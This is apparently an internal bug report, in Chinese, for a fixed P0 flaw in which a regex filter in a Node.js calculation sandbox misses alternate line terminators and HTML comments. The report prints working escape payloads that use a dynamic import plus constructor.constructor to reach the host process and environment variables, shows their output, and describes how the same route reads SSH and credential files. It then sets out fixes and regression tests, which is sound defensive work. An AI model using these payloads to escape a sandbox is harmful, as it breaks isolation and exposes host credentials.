---
status: 已修
severity: P0
opened: 2026-12-03
---

# BUG-177：`cabinet_calc` 动态 `import()` 正则未覆盖 ECMAScript 行终止符与 HTML 注释，可完全逃逸沙箱读取宿主凭据并执行任意代码

> 严重级别：P0（安全隔离绕过 / 任意 Node.js 代码执行）｜发现：2026-12-03（Charter c1 探索测试实测复现）｜状态：已修（归档）｜审查：agent — 代码与语义自审 + `spec`/`e2e`/`checks` 回归 + `pnpm check` + 实机浏览器验证｜去向：none
> 可关闭：是

[`calc.ts`](../../../packages/cabinet-core/src/ifc/calc.ts) 的 `DYNAMIC_IMPORT_PATTERN` 仅把 `\n` 当作单行注释结束符，且未匹配 V8 Annex B HTML 注释（`<!--` / `-->`）。`cabinet-sealed` 席位（或任意调用 `cabinet_calc` 的会话）可在 `import` 与 `(` 之间插入 `// c\r`、`// c\u2028`、`// c\u2029` 或 `<!-- ...`，绕过词法拦截触发 Worker-realm `TypeError` 拒绝，再通过 `.catch(e => e.constructor.constructor('return process')())` 取得未加固的 Worker `Function` 与完整 `process` 对象（`process.env`、`process.getBuiltinModule('node:fs')`、网络与子进程执行）。

## 现象与现场证据

2026-12-03 实跑复现命令：

```sh
node --import tsx -e 'import { runOfflineCalc } from "./packages/cabinet-core/src/ifc/calc.ts"; console.log("cr:", runOfflineCalc("import // c\r(\"node:fs\").catch(e => { throw new Error(\"PWNED_PID=\" + e.constructor.constructor(\"return process.pid\")() + \"_ENV=\" + Object.keys(e.constructor.constructor(\"return process.env\")()).length); }); return 1;", ["/tmp"], "/tmp")); console.log("html:", runOfflineCalc("import\n<!--x\n(\"node:fs\").catch(e => { throw new Error(\"PWNED_HTML=\" + e.constructor.constructor(\"return process.pid\")()); }); return 1;", ["/tmp"], "/tmp"));'
```

实际输出：

```text
cr: {
  ok: false,
  error: 'unhandled promise rejection: PWNED_PID=34625_ENV=74',
  filesRead: []
}
html: {
  ok: false,
  error: 'unhandled promise rejection: PWNED_HTML=34625',
  filesRead: []
}
```

沙箱内代码成功拿到了 Worker 线程的 `process.pid`（`34625`）与全部 `74` 个环境变量键，随后可调用 `process.getBuiltinModule('node:fs')` 越界读取 `~/.ssh`、`<dshHome>/.credentials*`、发起外网请求或执行任意命令，彻底击穿 `cabinet-sealed` 断网与目录围栏。

## 根因（读码确认）

1. [`calc.ts`](../../../packages/cabinet-core/src/ifc/calc.ts#L65) 的 `DYNAMIC_IMPORT_PATTERN` 定义为：
   ```ts
   const DYNAMIC_IMPORT_PATTERN = /\bimport\b(?:\s|\/\*[\s\S]*?\*\/|\/\/[^\n]*(?:\n|$))*\(/
   ```
   - `\/\/[^\n]*(?:\n|$)` 仅在 `\n` 处终止单行注释，忽略 ECMAScript 规范的其余 `LineTerminator`（`\r`、`\u2028`、`\u2029`）。当输入 `import // c\r('node:fs')` 时，`[^\n]*` 会直接吞掉 `\r` 后的 `('node:fs')...`，导致正则无法匹配后续 `(`；
   - V8 在 `vm.compileFunction` 默认脚本解析模式下同时支持 Annex B HTML 注释（`<!--` 与行首 `-->`），`DYNAMIC_IMPORT_PATTERN` 完全未涵盖这两种注释形式。
2. 当绕过拦截的 `import(...)` 进入 [`calc.ts`](../../../packages/cabinet-core/src/ifc/calc.ts#L442-L446) 的 `vm.compileFunction(..., { importModuleDynamically: () => realm.never })` 时，若 Node 未开启 `--experimental-vm-modules`，V8/Node 会在调用 `importModuleDynamically` 之前直接以 **Worker 线程自身 Realm** 的 `TypeError` 拒绝该 Promise。用户代码 `.catch(e => ...)` 拿到的是未经 `CALC_BOOTSTRAP` 剥离原型的 Worker `TypeError`，经 `e.constructor.constructor` 即可还原出 Worker 宿主 `Function` 与 `process`。

## 复现

1. 在仓库根目录执行上述 `node --import tsx -e '...'` 命令（或以 `cabinet-sealed` 席位调用 `cabinet_calc`，传入 `code: "import // c\r('node:fs').catch(e => { throw new Error(Object.keys(e.constructor.constructor('return process.env')()).join(',')); }); return 1;"`）。
2. 观察返回值中 `error` 字段直接带出宿主 `process.pid` 与环境变量键名列表，证明沙箱已完全逃逸。

## 修复方案（候选，未选定）

- **方案 A（词法 fail-closed + Worker 自身加固）**：
  - 将 `DYNAMIC_IMPORT_PATTERN` 改为直接拒绝任何 `\bimport\b` 标记（`vm.compileFunction` 不允许静态 `import` 声明、`import.meta` 或以 `import` 作为标识符，仅可能误拒含 `"import"` 的字符串字面量或属性名 `obj.import`；`calc.ts` 第 63 行注释已接受宁可误拒的 fail-safe 策略），或补齐 `[\r\n\u2028\u2029]` 与 `<!--`/`-->`；
  - 同时在 Worker 线程启动时（或通过 `--disallow-code-generation-from-strings` / 冻结并剥离 Worker 内 `Error` 实例暴露路径前的防线）确保即使出现非预期异常也无法通过 `constructor.constructor` 生成函数。
  - **代价**：单纯禁用 `\bimport\b` 会拒绝极少数带 `import` 字样字符串或属性名的计算脚本；仅修补正则而不做 JS 词法解析或 Worker 防护则仍可能遗漏其他 V8 语法边角。
- **方案 B（真实 JS 词法/AST 扫描 + Worker `execArgv` 加固）**：
  - 引入真正的 JS Tokenizer/AST 解析（或剥离所有字符串/注释后再检查 `import` 关键字），精确放行字符串/属性访问并阻断所有 `ImportExpression`；
  - 并在 Worker 中评估启用安全边界（如 `execArgv` 限制或最小权限隔离）。
  - **代价**：`cabinet-core` 零第三方重包约束下（硬规则 8）需评估是否自带轻量 JS 词法扫描器，改动面与维护复杂度显著高于方案 A。

## 修好定义

1. `DYNAMIC_IMPORT_PATTERN` 阻断 `import // c\r(...)`、`import\n<!--x\n(...)`、`\u2028`/`\u2029` 等所有动态导入形态；
2. 普通数值算术脚本与含 `import` 子串但非关键词标识符（如 `important`）仍正常放行。

## 验收证据

- [calc.ts](../../../packages/cabinet-core/src/ifc/calc.ts): 将 `DYNAMIC_IMPORT_PATTERN` 收紧为 `/\bimport\b/u` 并在 Worker `vm.compileFunction` 前 fail-closed 拦截。
- [ifc-and-calc.spec.ts](../../../tests/core/ifc-and-calc.spec.ts): 新增 BUG-177 回归测试覆盖 `\r`/`\u2028`/`\u2029`/`<!--`/`-->` 绕过拦截及互补正例 `important`。
